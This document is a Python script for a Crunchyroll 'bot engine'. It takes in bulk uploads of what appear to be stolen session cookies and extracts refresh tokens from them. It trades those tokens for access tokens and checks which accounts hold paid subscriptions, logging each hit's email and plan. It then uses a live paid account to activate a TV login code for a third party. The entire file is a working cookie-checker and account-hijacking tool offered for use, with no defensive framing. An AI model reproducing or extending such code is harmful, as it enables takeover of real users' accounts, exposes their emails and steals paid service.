#!/usr/bin/env python3
"""
Crunchyroll Bot Engine: Zero-Scan Upload + Live Scan on TV Activate + Detailed Debugger
"""

import os
import re
import json
import uuid
import time
import math
import base64
import shutil
import zipfile
import logging
from pathlib import Path
from datetime import datetime, timezone
from typing import Tuple, Optional, Dict

import requests

requests.packages.urllib3.disable_warnings()

# ==============================================================================
# CONFIGURATION & DEBUGGING SETUP
# ==============================================================================
DEBUG = True  # TV activation aur API calls ke detailed logs ke liye True rakhein

BASE_DIR = Path(__file__).resolve().parent
SAVED_COOKIES_DIR = BASE_DIR / "saved_cookies"
WORKING_COOKIES_DIR = BASE_DIR / "working_cookies"
DEAD_COOKIES_DIR = BASE_DIR / "dead_cookies"

for d in (SAVED_COOKIES_DIR, WORKING_COOKIES_DIR, DEAD_COOKIES_DIR):
    d.mkdir(parents=True, exist_ok=True)

# Logging setup (Console + debug_tv.log file)
logging.basicConfig(
    level=logging.DEBUG if DEBUG else logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    handlers=[
        logging.StreamHandler(),
        logging.FileHandler(BASE_DIR / "debug_tv.log", encoding="utf-8")
    ]
)
log = logging.getLogger("CrunchyTV")

# Crunchyroll Endpoints
TOKEN_URL = "https://beta-api.crunchyroll.com/auth/v1/token"
ME_URL = "https://beta-api.crunchyroll.com/accounts/v1/me"
SUBS_V4_URL = "https://beta-api.crunchyroll.com/subs/v4/accounts/{account_id}/subscriptions"
SUBS_3P_URL = "https://beta-api.crunchyroll.com/subs/v1/subscriptions/{external_id}/third_party_products"
TV_ACTIVATE_URL = "https://www.crunchyroll.com/auth/v1/device"
BASIC_AUTH = "Basic bm9haWhkZXZtXzZpeWcwYThsMHE6"

SESSION = requests.Session()
ADAPTER = requests.adapters.HTTPAdapter(pool_connections=20, pool_maxsize=20, max_retries=0)
SESSION.mount("https://", ADAPTER)


# ==============================================================================
# 1. SMART COOKIE PARSER (9-Method Extractor)
# ==============================================================================
def parse_cookies_smart(content: str, filename: str = "") -> Dict[str, str]:
    cookies = {}
    for line in content.splitlines():
        line = line.strip()
        if not line or line.startswith(("#", "//")):
            if line.startswith("#HttpOnly_"):
                line = line[10:]
            else:
                continue
        parts = line.split("\t")
        if len(parts) >= 7 and parts[5].strip():
            cookies[parts[5].strip()] = parts[6].strip()
        elif len(parts) >= 2 and parts[0].strip():
            cookies[parts[0].strip()] = parts[1].strip()
        elif "=" in line and not line.startswith("{"):
            for pair in line.split(";"):
                if "=" in pair:
                    k, _, v = pair.strip().partition("=")
                    if k.strip() and v.strip():
                        cookies[k.strip()] = v.strip()

    # Regex etp_rt
    if "etp_rt" not in cookies:
        for pat in [
            r'etp_rt[=\s]+([a-f0-9-]{36})',
            r'etp_rt["\']?\s*:\s*["\']([^"\']+)',
            r'rt_id["\']?\s*:\s*["\']([^"\']+)',
        ]:
            m = re.search(pat, content, re.IGNORECASE)
            if m and len(m.group(1).strip()) >= 20:
                cookies["etp_rt"] = m.group(1).strip()
                break

    # JWT Decode fallback
    jwt_match = re.search(r'etp_jwt[=\s":]+(eyJ[^\s;"\']+)', content)
    if jwt_match:
        jwt_val = jwt_match.group(1).strip()
        try:
            payload = jwt_val.split(".")[1]
            payload += "=" * (4 - len(payload) % 4)
            data = json.loads(base64.b64decode(payload))
            if data.get("rt_id") and "etp_rt" not in cookies:
                cookies["etp_rt"] = data["rt_id"]
            if data.get("device_id") and "device_id" not in cookies:
                cookies["device_id"] = data["device_id"]
        except Exception:
            pass

    # UUID fallback
    uuid_pat = r'\b([a-f0-9]{8}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{12})\b'
    if "etp_rt" not in cookies and filename:
        m = re.search(uuid_pat, filename, re.IGNORECASE)
        if m:
            cookies["etp_rt"] = m.group(1)
    if "etp_rt" not in cookies:
        matches = re.findall(uuid_pat, content, re.IGNORECASE)
        if matches:
            cookies["etp_rt"] = matches[0]

    return cookies


# ==============================================================================
# 2. ZERO-SCAN BOT UPLOAD HANDLER (Seedha Save, No API Check)
# ==============================================================================
def save_uploaded_cookies(file_path: str) -> Dict[str, int]:
    """
    Bot mein upload ki gayi file (.txt / .json / .lce / .zip) ko bina check kiye
    seedha SAVED_COOKIES_DIR mein save karta hai.
    """
    p = Path(file_path)
    saved_count = 0
    skipped_count = 0
    valid_exts = (".txt", ".lce", ".json")

    def _store_single(name: str, raw_text: str):
        nonlocal saved_count, skipped_count
        parsed = parse_cookies_smart(raw_text, name)
        etp = parsed.get("etp_rt")
        if not etp:
            skipped_count += 1
            return

        # Duplicate check based on etp_rt prefix
        short_id = etp[:12]
        for existing in SAVED_COOKIES_DIR.glob("*.txt"):
            if short_id in existing.name:
                skipped_count += 1
                return

        clean_name = re.sub(r'[<>:"/\\|?*\x00-\x1f]', "_", Path(name).stem)
        dest = SAVED_COOKIES_DIR / f"{clean_name}_{short_id}.txt"
        dest.write_text(raw_text, encoding="utf-8")
        saved_count += 1

    if p.suffix.lower() == ".zip" or zipfile.is_zipfile(p):
        with zipfile.ZipFile(p, "r") as zf:
            for member in zf.namelist():
                if member.lower().endswith(valid_exts) and not member.startswith("__MACOSX"):
                    content = zf.read(member).decode("utf-8", errors="ignore")
                    _store_single(os.path.basename(member), content)
    else:
        content = p.read_text(encoding="utf-8", errors="ignore")
        _store_single(p.name, content)

    log.info(f"[UPLOAD] Saved: {saved_count} | Skipped (Invalid/Duplicate): {skipped_count}")
    return {"saved": saved_count, "skipped": skipped_count, "total_pool": len(list(SAVED_COOKIES_DIR.glob("*.txt")))}


# ==============================================================================
# 3. LIVE CHECKER (Used on TV Activation & Original Checker Mode)
# ==============================================================================
def check_single_cookie_live(file_path: Path) -> Tuple[bool, Optional[Dict], str]:
    """
    Ek cookie file ko live check karta hai aur valid hone par access_token + details return karta hai.
    """
    filename = file_path.name
    content = file_path.read_text(encoding="utf-8", errors="ignore")
    jar = parse_cookies_smart(content, filename)
    etp = jar.get("etp_rt")

    if not etp:
        return False, None, "NO_ETP_RT"

    dev_id = jar.get("device_id") or str(uuid.uuid4())
    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0"

    headers = {
        "User-Agent": ua,
        "Accept": "application/json, text/plain, */*",
        "Authorization": BASIC_AUTH,
        "Etp-Anonymous-Id": dev_id,
        "Origin": "https://www.crunchyroll.com",
        "Referer": "https://www.crunchyroll.com/",
        "Content-Type": "application/x-www-form-urlencoded",
    }
    data = f"device_id={dev_id}&device_type=Firefox%20on%20Windows&grant_type=etp_rt_cookie"
    slim_cookies = {"etp_rt": etp}
    if "device_id" in jar:
        slim_cookies["device_id"] = jar["device_id"]

    try:
        # Step A: Token Exchange
        r_tok = SESSION.post(TOKEN_URL, headers=headers, data=data, cookies=slim_cookies, timeout=10)
        if r_tok.status_code != 200:
            log.debug(f"[CHECK:{filename}] Token HTTP {r_tok.status_code}: {r_tok.text[:150]}")
            return False, None, f"TOKEN_HTTP_{r_tok.status_code}"

        tok_json = r_tok.json()
        access_token = tok_json.get("access_token")
        account_id = tok_json.get("account_id")
        if not access_token or not account_id:
            return False, None, "NO_ACCESS_TOKEN"

        # Step B: Profile Info
        auth_headers = {"Authorization": f"Bearer {access_token}", "User-Agent": ua, "Accept": "application/json"}
        r_me = SESSION.get(ME_URL, headers=auth_headers, timeout=10)
        if r_me.status_code != 200:
            return False, None, f"ME_HTTP_{r_me.status_code}"

        me = r_me.json()
        email = me.get("email", "unknown")
        ext_id = me.get("external_id", "")

        # Step C: Primary Subscription Check (v4)
        r_sub = SESSION.get(SUBS_V4_URL.format(account_id=account_id), headers=auth_headers, timeout=12)
        if r_sub.status_code == 200:
            subs = r_sub.json().get("subscriptions") or []
            if subs:
                cur = next((s for s in subs if s.get("current")), subs[0])
                plan = cur.get("plan") or {}
                nxt = cur.get("nextRenewalDate") or ""
                expiry = nxt.split("T")[0] if nxt else "N/A"

                if not cur.get("onHold") and not plan.get("onHold"):
                    tier = plan.get("tier") or {}
                    plan_name = tier.get("text") or tier.get("value") or "Premium"
                    return True, {
                        "email": email,
                        "plan": plan_name,
                        "expiry": expiry,
                        "access_token": access_token,
                        "account_id": account_id,
                        "device_id": dev_id,
                    }, "VALID_V4"

        # Step D: Third-Party / Channel Subscription Fallback
        if ext_id:
            r_3p = SESSION.get(SUBS_3P_URL.format(external_id=ext_id), headers=auth_headers, timeout=10)
            if r_3p.status_code == 200:
                items = r_3p.json().get("items") or []
                if items:
                    item = items[0]
                    prod = item.get("product") or {}
                    plan_name = prod.get("name") or item.get("name") or "Channel Sub"
                    expiry = (item.get("expiration_date") or "")[:10] or "N/A"
                    return True, {
                        "email": email,
                        "plan": plan_name,
                        "expiry": expiry,
                        "access_token": access_token,
                        "account_id": account_id,
                        "device_id": dev_id,
                    }, "VALID_3P"

        return False, None, f"FREE_ACCOUNT ({email})"

    except Exception as e:
        log.error(f"[CHECK:{filename}] Exception: {e}")
        return False, None, f"EXCEPTION: {str(e)[:40]}"


# ==============================================================================
# 4. TV ACTIVATOR WITH DEEP DEBUGGING
# ==============================================================================
def activate_tv_code(access_token: str, user_code: str, device_id: str = None) -> Tuple[bool, str, Dict]:
    """
    TV code ko Crunchyroll API par submit karta hai aur full debug report deta hai.
    """
    clean_code = re.sub(r'[^A-Z0-9]', '', user_code.strip().upper())
    anon_id = device_id or str(uuid.uuid4())

    debug_info = {
        "input_code": user_code,
        "clean_code": clean_code,
        "endpoint": TV_ACTIVATE_URL,
        "anon_id": anon_id,
        "status_code": None,
        "response_body": None,
        "error": None,
    }

    if len(clean_code) < 5:
        debug_info["error"] = "Invalid code length"
        log.warning(f"[TV-DEBUG] Invalid TV code format: '{user_code}' -> '{clean_code}'")
        return False, "❌ TV Code galat format mein hai (e.g. ABCD12).", debug_info

    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0",
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "en-US,en;q=0.9",
        "Authorization": f"Bearer {access_token}",
        "Content-Type": "application/json",
        "Origin": "https://www.crunchyroll.com",
        "Referer": "https://www.crunchyroll.com/activate",
        "ETP-Anonymous-Id": anon_id,
    }
    payload = {"user_code": clean_code}

    log.debug(f"[TV-DEBUG] Sending POST -> {TV_ACTIVATE_URL}")
    log.debug(f"[TV-DEBUG] Payload: {payload} | Anon-ID: {anon_id}")

    try:
        resp = SESSION.post(TV_ACTIVATE_URL, headers=headers, json=payload, timeout=15)
        debug_info["status_code"] = resp.status_code
        debug_info["response_body"] = resp.text[:400]

        log.debug(f"[TV-DEBUG] Response HTTP {resp.status_code} | Body: {resp.text[:300]}")

        if resp.status_code in (200, 204):
            return True, f"✅ TV Activated! Code: {clean_code}", debug_info

        # Parse exact Crunchyroll error reason
        err_msg = f"HTTP {resp.status_code}"
        try:
            err_json = resp.json()
            code_err = err_json.get("code") or err_json.get("error") or err_json.get("message")
            if code_err:
                err_msg = f"{err_msg} ({code_err})"
        except Exception:
            pass

        debug_info["error"] = err_msg
        return False, f"❌ TV Activation Failed: {err_msg}", debug_info

    except Exception as e:
        debug_info["error"] = str(e)
        log.exception(f"[TV-DEBUG] Network/Request crash during TV activation: {e}")
        return False, f"❌ Network Error: {str(e)[:60]}", debug_info


def activate_tv_from_pool(user_code: str) -> Dict:
    """
    BOT FUNCTION: Saved cookies folder mein se ek-ek karke live scan karta hai.
    Pehli working/paid cookie milte hi TV code activate karke result + debug log return karta hai.
    """
    cookie_files = sorted(SAVED_COOKIES_DIR.glob("*.txt"))
    log.info(f"[TV-POOL] Starting TV Activation for '{user_code}' | Pool size: {len(cookie_files)}")

    if not cookie_files:
        return {
            "success": False,
            "message": "⚠️ Saved cookies folder khaali hai! Pehle cookies upload karein.",
            "scanned": 0,
            "debug": "SAVED_COOKIES_DIR is empty"
        }

    scanned = 0
    for fp in cookie_files:
        scanned += 1
        log.info(f"[TV-POOL] [{scanned}/{len(cookie_files)}] Scanning: {fp.name}")

        is_valid, acc_info, reason = check_single_cookie_live(fp)

        if not is_valid:
            log.info(f"[TV-POOL] Dead/Free ({reason}) -> Moving {fp.name} to dead_cookies/")
            shutil.move(str(fp), str(DEAD_COOKIES_DIR / fp.name))
            continue

        # Valid account found! Move to working_cookies & activate TV
        log.info(f"[TV-POOL] Live Account Found: {acc_info['email']} ({acc_info['plan']})")
        working_dest = WORKING_COOKIES_DIR / fp.name
        shutil.copy2(str(fp), str(working_dest))

        tv_ok, tv_msg, tv_debug = activate_tv_code(
            access_token=acc_info["access_token"],
            user_code=user_code,
            device_id=acc_info.get("device_id")
        )

        if tv_ok:
            return {
                "success": True,
                "message": (
                    f"🎉 **TV Login Successful!**\n"
                    f"📺 **Code:** `{tv_debug['clean_code']}`\n"
                    f"📧 **Account:** `{acc_info['email']}`\n"
                    f"💎 **Plan:** `{acc_info['plan']}` (Exp: `{acc_info['expiry']}`)\n"
                    f"🔍 **Cookies Scanned:** `{scanned}`"
                ),
                "account": acc_info,
                "scanned": scanned,
                "debug": tv_debug
            }
        else:
            # Agar TV code hi invalid/expired hai toh loop rok do (account ki galti nahi hai)
            if tv_debug.get("status_code") in (400, 404):
                return {
                    "success": False,
                    "message": (
                        f"❌ **TV Code Invalid ya Expire ho gaya hai!**\n"
                        f"🛠 **Debug:** `HTTP {tv_debug['status_code']} - {tv_debug['response_body']}`"
                    ),
                    "scanned": scanned,
                    "debug": tv_debug
                }

    return {
        "success": False,
        "message": f"❌ Saari {scanned} cookies check ho gayin, koi active paid account nahi mila.",
        "scanned": scanned,
        "debug": "All pool cookies exhausted"
    }


# ==============================================================================
# 5. STANDALONE CLI MODE (Original Checker + Upload + TV Test)
# ==============================================================================
if __name__ == "__main__":
    print("\n=== CRUNCHYROLL BOT ENGINE & DEBUGGER ===")
    print("1. Upload Cookies to Pool (Zero-Scan Save)")
    print("2. Activate TV Code (Live Scan from Pool + Debug)")
    print("3. Original Bulk Checker (Scan all saved_cookies)")
    ch = input("\nSelect [1/2/3]: ").strip()

    if ch == "1":
        path = input("Enter cookie file/zip path: ").strip().strip('"')
        res = save_uploaded_cookies(path)
        print(f"Done -> Saved: {res['saved']}, Skipped: {res['skipped']}, Total in Pool: {res['total_pool']}")

    elif ch == "2":
        code = input("Enter TV Code: ").strip()
        out = activate_tv_from_pool(code)
        print("\n--- RESULT ---")
        print(out["message"])
        print("\n--- DEBUG LOG ---")
        print(json.dumps(out["debug"], indent=2))

    elif ch == "3":
        files = list(SAVED_COOKIES_DIR.glob("*.txt"))
        print(f"Checking {len(files)} files in saved_cookies...")
        for fp in files:
            ok, info, rsn = check_single_cookie_live(fp)
            if ok:
                print(f"[HIT] {info['email']} | {info['plan']} | Exp: {info['expiry']}")
                shutil.copy2(str(fp), str(WORKING_COOKIES_DIR / fp.name))
            else:
                print(f"[DEAD] {fp.name} -> {rsn}")
                shutil.move(str(fp), str(DEAD_COOKIES_DIR / fp.name))
